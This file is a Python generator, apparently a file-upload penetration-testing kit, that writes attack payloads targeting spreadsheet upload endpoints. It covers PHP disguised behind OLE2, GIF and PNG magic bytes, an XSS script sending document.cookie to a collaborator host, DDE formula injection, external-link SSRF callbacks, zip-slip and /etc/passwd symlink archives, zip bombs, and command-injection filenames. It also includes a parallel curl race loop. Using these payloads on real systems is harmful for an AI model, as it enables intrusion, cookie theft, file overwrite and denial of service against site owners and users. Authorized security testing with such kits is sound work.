#!/usr/bin/env python3
"""
xlsb-upload-testkit payload generator.

Pure-stdlib. Regenerates every payload under ./payloads/.

IMPORTANT: only run this against targets you are authorized to test.
Edit COLLAB below to point at your Burp Collaborator / interactsh / oob server.
"""
import os
import struct
import zipfile
import io
import shutil

# >>> Configure before generating <<<
COLLAB = "https://REPLACE-WITH-YOUR-COLLABORATOR.com"
OUT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "payloads")

CFB_MAGIC = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"


# ---------------------------------------------------------------- CFB writer
def write_cfb(path, streams):
    """Write a minimal Compound File Binary (OLE2) container.

    streams: list of (name, data). All streams are small so they live in the
    mini stream. Produces a structurally valid container with correct
    signature D0 CF 11 E0 A1 B1 1A E1 (what .xls/.xlsb parsers sniff for).
    The Workbook stream body is attacker-controlled bytes.
    """
    SECTOR = 512
    MINI = 64
    FREESECT = 0xFFFFFFFF
    ENDOFCHAIN = 0xFFFFFFFE
    FATSECT = 0xFFFFFFFD
    NOSTREAM = 0xFFFFFFFF

    # --- mini stream + miniFAT ---
    mini = bytearray()
    minifat = []
    meta = {}
    for name, data in streams:
        pad = (-len(data)) % MINI
        start = len(minifat)
        n_sec = (len(data) + pad) // MINI
        for i in range(n_sec):
            minifat.append(start + i + 1 if i < n_sec - 1 else ENDOFCHAIN)
        mini += data + b"\x00" * pad
        meta[name] = (start, len(data))

    # --- directory ---
    order = sorted(streams, key=lambda nd: nd[0].lower())
    entries = []
    root = {
        "name": "Root Entry", "type": 5,
        "child": 1 if order else NOSTREAM,
        "start": 0, "size": len(mini),  # start patched after layout
    }
    entries.append(root)
    for i, (name, data) in enumerate(order):
        start, size = meta[name]
        entries.append({
            "name": name, "type": 2,
            "left": NOSTREAM,
            "right": (i + 2) if i < len(order) - 1 else NOSTREAM,
            "child": NOSTREAM,
            "start": start, "size": size,
        })

    # --- sector layout (needed before serializing dir entries) ---
    n_mf = max(1, (len(minifat) * 4 + SECTOR - 1) // SECTOR)
    n_dir = max(1, (128 * len(entries) + SECTOR - 1) // SECTOR)
    n_ms = max(1, (len(mini) + SECTOR - 1) // SECTOR)
    n_fat = 1
    while True:
        total = n_mf + n_dir + n_ms + n_fat
        need = (total * 4 + SECTOR - 1) // SECTOR
        if need == n_fat:
            break
        n_fat = need
    root["start"] = n_mf + n_dir  # mini stream lives right after the directory

    dirdata = bytearray()
    for e in entries:
        rec = bytearray(128)
        nb = e["name"].encode("utf-16-le") + b"\x00\x00"
        rec[0:len(nb)] = nb[:64]
        struct.pack_into("<H", rec, 0x40, min(len(nb), 64))
        rec[0x42] = e["type"]
        rec[0x43] = 1
        struct.pack_into("<I", rec, 0x44, e.get("left", NOSTREAM))
        struct.pack_into("<I", rec, 0x48, e.get("right", NOSTREAM))
        struct.pack_into("<I", rec, 0x4C, e.get("child", NOSTREAM))
        struct.pack_into("<I", rec, 0x74, e["start"])
        struct.pack_into("<Q", rec, 0x78, e["size"])
        dirdata += rec

    sec_mf, sec_dir, sec_ms, sec_fat = 0, n_mf, n_mf + n_dir, n_mf + n_dir + n_ms

    fat = [FREESECT] * (n_fat * (SECTOR // 4))
    for i in range(n_mf):
        fat[sec_mf + i] = sec_mf + i + 1 if i < n_mf - 1 else ENDOFCHAIN
    for i in range(n_dir):
        fat[sec_dir + i] = sec_dir + i + 1 if i < n_dir - 1 else ENDOFCHAIN
    for i in range(n_ms):
        fat[sec_ms + i] = sec_ms + i + 1 if i < n_ms - 1 else ENDOFCHAIN
    for i in range(n_fat):
        fat[sec_fat + i] = FATSECT

    # --- header ---
    hdr = bytearray(SECTOR)
    hdr[0:8] = CFB_MAGIC
    struct.pack_into("<H", hdr, 0x18, 0x003E)      # minor
    struct.pack_into("<H", hdr, 0x1A, 3)           # major (512-byte sectors)
    struct.pack_into("<H", hdr, 0x1C, 0xFFFE)      # byte order
    struct.pack_into("<H", hdr, 0x1E, 9)           # sector shift
    struct.pack_into("<H", hdr, 0x20, 6)           # mini sector shift
    struct.pack_into("<I", hdr, 0x28, 0)           # num dir sectors (v3)
    struct.pack_into("<I", hdr, 0x2C, n_fat)
    struct.pack_into("<I", hdr, 0x30, sec_dir)     # first dir sector
    struct.pack_into("<I", hdr, 0x34, 0)           # transaction sig
    struct.pack_into("<I", hdr, 0x38, 4096)        # mini stream cutoff
    struct.pack_into("<I", hdr, 0x3C, sec_mf)      # first MiniFAT sector
    struct.pack_into("<I", hdr, 0x40, n_mf)
    struct.pack_into("<I", hdr, 0x44, ENDOFCHAIN)  # first DIFAT
    struct.pack_into("<I", hdr, 0x48, 0)           # num DIFAT
    for i in range(n_fat):
        struct.pack_into("<I", hdr, 0x4C + 4 * i, sec_fat + i)

    def sec_bytes(b):
        return bytes(b) + b"\x00" * (-len(b) % SECTOR)

    minifat_b = sec_bytes(struct.pack("<%dI" % len(minifat), *minifat))
    fat_b = sec_bytes(struct.pack("<%dI" % len(fat), *fat))

    with open(path, "wb") as f:
        f.write(hdr)
        f.write(minifat_b)
        f.write(sec_bytes(dirdata))
        f.write(sec_bytes(mini))
        f.write(fat_b)


def make_xlsb(path, workbook_body, extra_streams=None):
    streams = [("Workbook", workbook_body)]
    if extra_streams:
        streams += extra_streams
    write_cfb(path, streams)


# ---------------------------------------------------------------- xlsx writer
CT = "http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"
SS = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
RS = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"


def sheet_xml(rows):
    """rows: list of list of cell dicts {ref, t: 'str'|'f'|'inline', v}"""
    out = ['<?xml version="1.0" encoding="UTF-8" standalone="yes"?>',
           f'<worksheet xmlns="{SS}" xmlns:r="{RS}"><sheetData>']
    for r, cells in enumerate(rows, 1):
        out.append(f'<row r="{r}">')
        for c in cells:
            ref = c.get("ref", f"A{r}")
            if c["t"] == "f":
                out.append(f'<c r="{ref}"><f>{c["v"]}</f></c>')
            elif c["t"] == "inline":
                out.append(f'<c r="{ref}" t="inlineStr"><is><t>{c["v"]}</t></is></c>')
            else:
                out.append(f'<c r="{ref}"><v>{c["v"]}</v></c>')
        out.append("</row>")
    out.append("</sheetData></worksheet>")
    return "".join(out)


def make_xlsx(path, rows, external_url=None):
    sheet = sheet_xml(rows)
    external = external_url is not None
    wb = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
          f'<workbook xmlns="{SS}" xmlns:r="{RS}"><sheets>'
          f'<sheet name="Sheet1" sheetId="1" r:id="rId1"/>'
          f'</sheets>'
          + ('<externalReferences><externalReference r:id="rId3"/>'
             '</externalReferences>' if external else '')
          + '</workbook>')
    wb_rels = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
               '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
               '<Relationship Id="rId1" Type="%s/worksheet" Target="worksheets/sheet1.xml"/>'
               '<Relationship Id="rId2" Type="%s/styles" Target="styles.xml"/>'
               % (CT, CT)
               + ('<Relationship Id="rId3" Type="%s/externalLink" '
                  'Target="externalLinks/externalLink1.xml"/>' % CT if external else '')
               + '</Relationships>')
    types = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
             '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
             '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
             '<Default Extension="xml" ContentType="application/xml"/>'
             '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
             '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
             + ('<Override PartName="/xl/externalLinks/externalLink1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.externalLink+xml"/>' if external else '')
             + '</Types>')
    root_rels = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                 '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                 '<Relationship Id="rId1" Type="%s" Target="xl/workbook.xml"/>'
                 '</Relationships>' % CT)
    styles = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
              f'<styleSheet xmlns="{SS}"/>')
    extlink = (f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
               f'<externalLink xmlns="{SS}" xmlns:r="{RS}">'
               f'<externalBook r:id="rId1">'
               f'<sheetNames><sheetName val="Sheet1"/></sheetNames>'
               f'</externalBook></externalLink>')
    extlink_rels = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                    '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                    '<Relationship Id="rId1" Type="%s/externalLinkPath" '
                    'Target="%s" TargetMode="External"/>'
                    '</Relationships>' % (CT, external_url))

    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", types)
        z.writestr("_rels/.rels", root_rels)
        z.writestr("xl/workbook.xml", wb)
        z.writestr("xl/_rels/workbook.xml.rels", wb_rels)
        z.writestr("xl/styles.xml", styles)
        z.writestr("xl/worksheets/sheet1.xml", sheet)
        if external:
            z.writestr("xl/externalLinks/externalLink1.xml", extlink)
            z.writestr("xl/externalLinks/_rels/externalLink1.xml.rels", extlink_rels)


# ---------------------------------------------------------------- helpers
def w(path, data, binary=False):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    mode = "wb" if binary else "w"
    with open(path, mode) as f:
        f.write(data)


def d(dirpath):
    os.makedirs(os.path.join(OUT, dirpath), exist_ok=True)


# ---------------------------------------------------------------- payloads
def gen_extensions():
    d("01_extensions")
    base = os.path.join(OUT, "01_extensions")

    html_body = """<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>xlsb upload test</title></head>
<body><h1>HTML served as xlsb</h1>
<script>alert('xss-if-inline-served: '+document.domain)</script>
</body></html>"""

    # same HTML payload under many extension tricks
    for fname in ["html_as_xlsb.xlsb", "html_as_XLSB.XLSB", "html_as_xlsb.jpg",
                  "html_as_xlsb.php", "html_as_xlsb.jsp", "html_as_xlsb.aspx",
                  "html_as_xlsb.svg", "html_as_xlsb.xlsb.jpg",
                  "html_as_jpg.xlsb", "html_as_php.xlsb",
                  "double_ext.xlsb.php", "double_ext.php.xlsb",
                  "semicolon.xlsb.php;.jpg", "semicolon.php;.xlsb"]:
        w(os.path.join(base, fname), html_body)

    # null-byte: filesystems strip \x00, so ship it URL-encoded for multipart
    w(os.path.join(base, "nullbyte_upload_as_file.xlsb%00.php"),
      html_body)
    w(os.path.join(base, "NOTE_nullbyte.txt"),
      "Null bytes cannot exist in on-disk filenames. In the multipart "
      "request set filename=\"evil.xlsb\\x00.php\" (literal 0x00 byte). "
      "Many stacks (Java, older PHP) truncate at the null byte and use the "
      "first extension for validation but the last for storage.\n")

    # path traversal in stored filename
    w(os.path.join(base, "NOTE_traversal.txt"),
      "Set filename=\"../../../../var/www/html/shell.php\" (or "
      "\"..\\..\\shell.asp\") in the multipart body. Some apps join the "
      "filename onto the storage path without sanitizing. Try both slash "
      "directions, URL-encoded %2e%2e%2f, and repeated ../ beyond depth "
      "limits.\n")


def gen_magic_bytes():
    d("02_magic_bytes")
    base = os.path.join(OUT, "02_magic_bytes")

    php = b"<?php /* PoC only */ phpinfo(); ?>\n"
    # 1) CFB magic + PHP body: passes an 8-byte magic sniff, body is PHP
    w(os.path.join(base, "cfb_magic_plus_php.xlsb"), CFB_MAGIC + php, binary=True)
    # 2) real CFB container whose Workbook stream starts with PHP
    make_xlsb(os.path.join(base, "valid_cfb_workbook_is_php.xlsb"), php)
    # 3) GIF89a + PHP classic
    w(os.path.join(base, "gif_magic_plus_php.gif"),
      b"GIF89a;" + php, binary=True)
    # 4) PNG magic + PHP
    w(os.path.join(base, "png_magic_plus_php.png"),
      b"\x89PNG\r\n\x1a\n" + php, binary=True)
    # 5) CFB magic + HTML (served inline => XSS, sniffed as xlsb)
    w(os.path.join(base, "cfb_magic_plus_html.xlsb"),
      CFB_MAGIC + b"\n<!DOCTYPE html><script>alert(document.domain)</script>",
      binary=True)
    w(os.path.join(base, "NOTE.txt"),
      "Upload these and observe: does the server check extension only, "
      "magic bytes only, both, or neither? Files 1-4 test whether a "
      "magic-byte check can be satisfied while the payload body is "
      "something else. File 2 is a structurally valid OLE2 container "
      "(olefile/POI will open it) whose Workbook stream contains PHP.\n")


def gen_archives():
    d("03_archives")
    base = os.path.join(OUT, "03_archives")

    marker = b"<!-- xlsb-upload-testkit zipslip marker: harmless text file -->\n"

    # zip-slip xlsx: real xlsx parts + traversal entries
    rows = [[{"t": "inline", "v": "zipslip test"}]]
    make_xlsx(os.path.join(base, "zipslip_test_clean.xlsx"), rows)
    with zipfile.ZipFile(os.path.join(base, "zipslip_clean_and_evil.xlsx"), "w") as z:
        make_rows = rows
        sheet = sheet_xml(make_rows)
        z.writestr("[Content_Types].xml", "x")
        z.writestr("xl/workbook.xml", "x")
        z.writestr("xl/worksheets/sheet1.xml", sheet)
        for entry in ["../../../../tmp/poc_zipslip.txt",
                      "..\\..\\..\\..\\tmp\\poc_zipslip_win.txt",
                      "/tmp/poc_zipslip_absolute.txt",
                      "....//....//tmp/poc_zipslip_double.txt"]:
            z.writestr(entry, marker)
        # symlink entry pointing at /etc/passwd (tests symlink-following extractors)
        zi = zipfile.ZipInfo("link_to_passwd")
        zi.external_attr = (0o120777 & 0xFFFF) << 16
        z.writestr(zi, "/etc/passwd")

    # recursive zip bomb: 25 layers, x10 fanout => 1e25 theoretical
    depth = 25
    fanout = 10
    inner = io.BytesIO(b"0" * 100)
    data = inner.getvalue()
    for i in range(depth):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            for j in range(fanout):
                z.writestr(f"layer{i}/copy{j}.zip", data)
        data = buf.getvalue()
    w(os.path.join(base, "zipbomb_recursive_25x10.zip"), data, binary=True)

    # flat zip bomb: 8MB of zeros -> ~8KB compressed
    w(os.path.join(base, "zipbomb_8mb_zeros.zip"),
      zipfile_compress_zeros(8 * 1024 * 1024), binary=True)

    w(os.path.join(base, "NOTE.txt"),
      "zipslip_clean_and_evil.xlsx: legit spreadsheet plus traversal entries. "
      "After upload, check for the marker files in tmp/webroot. The symlink "
      "entry tests extractors that follow links (data exfil of /etc/passwd "
      "into the extracted tree). The recursive bomb is 11KB on disk; a "
      "naive extractor that recurses without depth limits will melt. "
      "zipbomb_8mb_zeros.zip tests post-extraction size checks.\n")


def zipfile_compress_zeros(n):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("zeros.bin", b"\x00" * n)
    return buf.getvalue()


def gen_content_parsing():
    d("04_content_parsing")
    base = os.path.join(OUT, "04_content_parsing")

    # CSV/formula injection: as inline string (raw text survives CSV export)
    rows_csv = [
        [{"t": "inline", "v": "legit"}],
        [{"t": "inline", "v": "=cmd|'/c calc'!A1"}],
        [{"t": "inline", "v": "=HYPERLINK(\"{}/csv?leak=\"&A1,\"click\")".format(COLLAB)}],
        [{"t": "inline", "v": "+1+cmd|'/c calc'!A1"}],
        [{"t": "inline", "v": "-2+3+cmd|'/c calc'!A1"}],
        [{"t": "inline", "v": "@SUM(1+9)*cmd|'/c calc'!A1"}],
    ]
    make_xlsx(os.path.join(base, "formula_injection_csv_export.xlsx"), rows_csv)
    make_xlsb(os.path.join(base, "formula_injection_csv_export.xlsb"),
              b"=cmd|'/c calc'!A1\r\n"
              + "=HYPERLINK(\"{}/xlsb?leak=\",1)\r\n".format(COLLAB).encode())

    # formula injection as live formula (fires on open if rendered server-side)
    rows_f = [
        [{"t": "inline", "v": "formula test"}],
        [{"ref": "A2", "t": "f", "v": "HYPERLINK(\"{}/formula?x=\"&A1,\"click me\")".format(COLLAB)}],
    ]
    make_xlsx(os.path.join(base, "formula_live_hyperlink.xlsx"), rows_f)
    make_xlsb(os.path.join(base, "formula_live_hyperlink.xlsb"),
              'HYPERLINK("{}/xlsb-formula",1)'.format(COLLAB).encode())

    # external link: file-open triggers OOB request (blind SSRF canary)
    make_xlsx(os.path.join(base, "external_link_ssrf_canary.xlsx"),
              [[{"t": "inline", "v": "external link test"}]],
              external_url=COLLAB + "/external-link")

    # huge declared dimensions: tiny file claiming a giant grid
    bomb_sheet = ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
                  f'<worksheet xmlns="{SS}"><dimension ref="A1:XFD1048576"/>'
                  '<sheetData><row r="1"><c r="A1" t="inlineStr">'
                  "<is><t>dimension bomb</t></is></c></row></sheetData></worksheet>")
    with zipfile.ZipFile(os.path.join(base, "dimension_bomb.xlsx"), "w",
                         zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml",
                   '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                   '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                   '<Default Extension="xml" ContentType="application/xml"/>'
                   '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
                   '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
                   "</Types>")
        z.writestr("_rels/.rels",
                   '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                   f'<Relationship Id="rId1" Type="{CT}" Target="xl/workbook.xml"/>'
                   "</Relationships>")
        z.writestr("xl/workbook.xml",
                   f'<workbook xmlns="{SS}" xmlns:r="{RS}"><sheets>'
                   '<sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>')
        z.writestr("xl/_rels/workbook.xml.rels",
                   '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                   f'<Relationship Id="rId1" Type="{CT}/worksheet" Target="worksheets/sheet1.xml"/>'
                   "</Relationships>")
        z.writestr("xl/worksheets/sheet1.xml", bomb_sheet)
    w(os.path.join(base, "NOTE.txt"),
      "If the backend exports the sheet to CSV, the =/+/-/@ cells execute "
      "in Excel on the analyst's machine (DDE/CSV injection). The live "
      "HYPERLINK variants fire when the file is opened/previewed. "
      "external_link_ssrf_canary.xlsx phones home on open: a hit on "
      f"{COLLAB} proves the server fetched attacker-controlled URLs. "
      "dimension_bomb.xlsx is <1KB but claims 17 billion cells: parsers "
      "that preallocate on the dimension tag will OOM.\n")


def gen_corruption():
    d("05_corruption")
    base = os.path.join(OUT, "05_corruption")

    full = os.path.join(base, "_full_valid.xlsb")
    make_xlsb(full, b"BIFF12-placeholder: this stream holds arbitrary bytes")
    with open(full, "rb") as f:
        good = f.read()

    w(os.path.join(base, "truncated_300bytes.xlsb"), good[:300], binary=True)
    w(os.path.join(base, "truncated_100bytes.xlsb"), good[:100], binary=True)
    w(os.path.join(base, "empty_zero_bytes.xlsb"), b"", binary=True)
    w(os.path.join(base, "bad_magic_corrupt.xlsb"), b"\x00" * 512, binary=True)
    w(os.path.join(base, "random_noise.xlsb"), os.urandom(2048), binary=True)
    os.remove(full)
    w(os.path.join(base, "NOTE.txt"),
      "Watch responses for stack traces, internal paths, framework banners "
      "and library versions. Truncated/empty files reveal whether the app "
      "validates before or after storing (does a corrupt file still land "
      "in storage?). random_noise tests magic-byte enforcement.\n")


def gen_filenames():
    d("06_filenames")
    base = os.path.join(OUT, "06_filenames")

    xss_names = [
        "<script>alert(1)</script>.xlsb",
        "\"onerror=\"alert(1).xlsb",
        "xlsb'><img src=x onerror=alert(1)>.xlsb",
        "{{7*7}}.xlsb",
        "${7*7}.xlsb",
        ";sleep 5;.xlsb",
        "`id`.xlsb",
        "$(id).xlsb",
        "|id|.xlsb",
    ]
    for n in xss_names:
        w(os.path.join(base, n), "filename reflection test")

    w(os.path.join(base, "NOTE.txt"),
      "Upload each, then check every place the filename comes back: the "
      "download/preview page, JSON API responses, email notifications, "
      "admin audit logs, Content-Disposition header of the download. "
      "SSTI tokens {{7*7}}/${7*7} returning 49 reveal template injection; "
      "the shell metachar names test command injection if the name is "
      "passed to a converter (e.g. libreoffice --convert-to pdf <name>).\n")


def gen_html_xss():
    d("07_html_xss_inline_serving")
    base = os.path.join(OUT, "07_html_xss_inline_serving")

    w(os.path.join(base, "xss_plain.html.served_as_xlsb.xlsb"),
      """<!DOCTYPE html><html><body>
<h1>served inline?</h1>
<script>fetch('{}/c?c='+document.cookie).then(()=>{{}})</script>
</body></html>""".format(COLLAB))

    w(os.path.join(base, "excel_mso_html.xlsb"),
      """<html xmlns:x="urn:schemas-microsoft-com:office:excel">
<head><!--[if gte mso 9]><xml><x:ExcelWorkbook><x:ExcelWorksheets>
<x:ExcelWorksheet><x:Name>Poc</x:Name></x:ExcelWorksheet>
</x:ExcelWorksheets></x:ExcelWorkbook></xml><![endif]--></head>
<body><table><tr><td>opens in Excel AND renders in browser</td></tr></table>
<script>alert(document.domain)</script></body></html>""")

    w(os.path.join(base, "NOTE.txt"),
      "These matter only if the app serves uploads back inline "
      "(Content-Type text/html or sniffed). excel_mso_html.xlsb opens in "
      "Excel for victims using Office, and executes script if the browser "
      "renders it as HTML - useful when a preview endpoint exists.\n")


def gen_size_tests():
    d("08_size_and_race")
    base = os.path.join(OUT, "08_size_and_race")
    # keep repo small: modest sizes, script can scale
    for kb in (64, 512):
        make_xlsb(os.path.join(base, f"size_{kb}KB.xlsb"),
                  os.urandom(kb * 1024))
    w(os.path.join(base, "make_bigger.sh"),
      "#!/bin/sh\n# scale up: 5MB / 50MB / 500MB\n"
      "python3 - <<'EOF'\n"
      "import sys; sys.path.insert(0, '..')\n"
      "from generate_payloads import make_xlsb\n"
      "for mb in (5, 50, 500):\n"
      "    make_xlsb(f'size_{mb}MB.xlsb', b'\\x00' * (mb*1024*1024))\n"
      "EOF\n")
    w(os.path.join(base, "NOTE_race.txt"),
      "Race test: upload the same file many times concurrently "
      "(curl loop, 50 parallel) while renaming between variants "
      "(a.xlsb / a.php) - some validators check then move non-atomically. "
      "Also try: valid file passes validation, then a second request "
      "overwrites content before the move (TOCTOU). Use: "
      "for i in $(seq 1 50); do curl -s -F 'file=@size_64KB.xlsb' "
      "$TARGET/upload & done; wait\n")


def gen_eicar():
    d("10_eicar_av_test")
    base = os.path.join(OUT, "10_eicar_av_test")
    # EICAR standard AV test string - harmless, triggers scanners only.
    # Fetched live; fall back to the canonical constant if offline.
    eicar = None
    try:
        import urllib.request
        with urllib.request.urlopen(
                "https://secure.eicar.org/eicar.com.txt", timeout=10) as r:
            eicar = r.read()
    except Exception:
        pass
    if not eicar:
        eicar = (b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-"
                 b"TEST-FILE!$H+H*")

    make_xlsb(os.path.join(base, "xlsb_eicar_stream.xlsb"),
              b"BIFF12 placeholder workbook",
              extra_streams=[("eicar.com.txt", eicar)])

    native = ole10native("eicar.com.txt", "C:\\fake\\eicar.com.txt", eicar)
    make_xlsb(os.path.join(base, "xlsb_eicar_embedded_object.xlsb"),
              b"BIFF12 placeholder workbook",
              extra_streams=[("\x01Ole10Native", native)])

    xslt = ('<?xml version="1.0" encoding="UTF-8"?>\n'
            '<xsl:stylesheet version="1.0" '
            'xmlns:xsl="http://www.w3.org/1999/XSL/Transform">\n'
            '  <!-- EICAR AV-test string embedded as stylesheet data.\n'
            '       If a scanner flags this xslt, the pipeline inspects\n'
            '       text content, not just extension/magic bytes. -->\n'
            '  <xsl:variable name="eicar">' + eicar.decode('ascii')
            + '</xsl:variable>\n'
            '  <xsl:template match="/">\n'
            '    <result><eicar><xsl:value-of select="$eicar"/></eicar>'
            '</result>\n'
            '  </xsl:template>\n'
            '</xsl:stylesheet>\n')
    w(os.path.join(base, "eicar_embedded.xslt"), xslt)

    w(os.path.join(base, "NOTE.txt"),
      "EICAR is the industry-standard ANTIVIRUS TEST string - harmless,\n"
      "designed to be detected by scanners. Use these to answer: does the\n"
      "upload pipeline's malware scanning inspect container contents, or\n"
      "only the outer file? xlsb_eicar_stream: zip... OLE stream named\n"
      "eicar.com.txt. xlsb_eicar_embedded_object: Ole10Native structure.\n"
      "eicar_embedded.xslt: same string as XML text (tests content\n"
      "inspection of text-based uploads). If the outer .xlsb with no\n"
      "EICAR passes but these get quarantined, the scanner parses OLE\n"
      "containers. If ALL get quarantined including plain xlsb, it may\n"
      "flag on extension alone.\n")


def gen_eicar_zip():
    d("11_eicar_zip")
    base = os.path.join(OUT, "11_eicar_zip")
    # Official EICAR zip - real zip archive containing the AV test string.
    zipdata = None
    try:
        import urllib.request
        with urllib.request.urlopen(
                "https://secure.eicar.org/eicar_com.zip", timeout=10) as r:
            zipdata = r.read()
    except Exception:
        pass
    if not zipdata or not zipdata.startswith(b"PK\x03\x04"):
        import io
        buf = io.BytesIO()
        eicar_txt = (b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-"
                     b"TEST-FILE!$H+H*")
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("eicar.com", eicar_txt)
        zipdata = buf.getvalue()

    make_xlsb(os.path.join(base, "xlsb_with_eicar_zip_stream.xlsb"),
              b"BIFF12 placeholder workbook",
              extra_streams=[("eicar_com.zip", zipdata)])

    native = ole10native("eicar_com.zip", "C:\\fake\\eicar_com.zip", zipdata)
    make_xlsb(os.path.join(base, "xlsb_with_eicar_zip_object.xlsb"),
              b"BIFF12 placeholder workbook",
              extra_streams=[("\x01Ole10Native", native)])

    w(os.path.join(base, "NOTE.txt"),
      "A real zip archive (eicar_com.zip, official EICAR test file)\n"
      "embedded inside an xlsb container, two ways:\n"
      "  xlsb_with_eicar_zip_stream  - plain OLE stream holding raw zip bytes\n"
      "  xlsb_with_eicar_zip_object  - Ole10Native embedded-object structure\n"
      "If a scanner quarantines these, it recursively inspects archive\n"
      "content inside OLE containers (good). If only the outer zip gets\n"
      "flagged when uploaded directly but not these, scanning is shallow.\n"
      "EICAR is the harmless industry-standard AV test content.\n")


def ole10native(filename, srcpath, data):
    """Build an \\x01Ole10Native embedded-object stream (Excel Package)."""
    body = b"Embedded File\x00" + srcpath.encode() + b"\x00" + b"\x00" * 8
    body += b"C:\\Windows\\Temp\x00" + b"\x00" * 4
    body += struct.pack("<I", len(data)) + b"\x00" * 4 + b"\x00" + b"\x00" * 26
    body += struct.pack("<H", len(filename)) + filename.encode() + b"\x00"
    body += struct.pack("<I", len(data)) + b"\x00" * 4 + data
    return b"\x02\x00" + struct.pack("<H", len(body)) + body


def main():
    if os.path.exists(OUT):
        shutil.rmtree(OUT)
    gen_extensions()
    gen_magic_bytes()
    gen_archives()
    gen_content_parsing()
    gen_corruption()
    gen_filenames()
    gen_html_xss()
    gen_size_tests()
    gen_eicar()
    gen_eicar_zip()
    print(f"[+] payloads written to {OUT}")


if __name__ == "__main__":
    main()
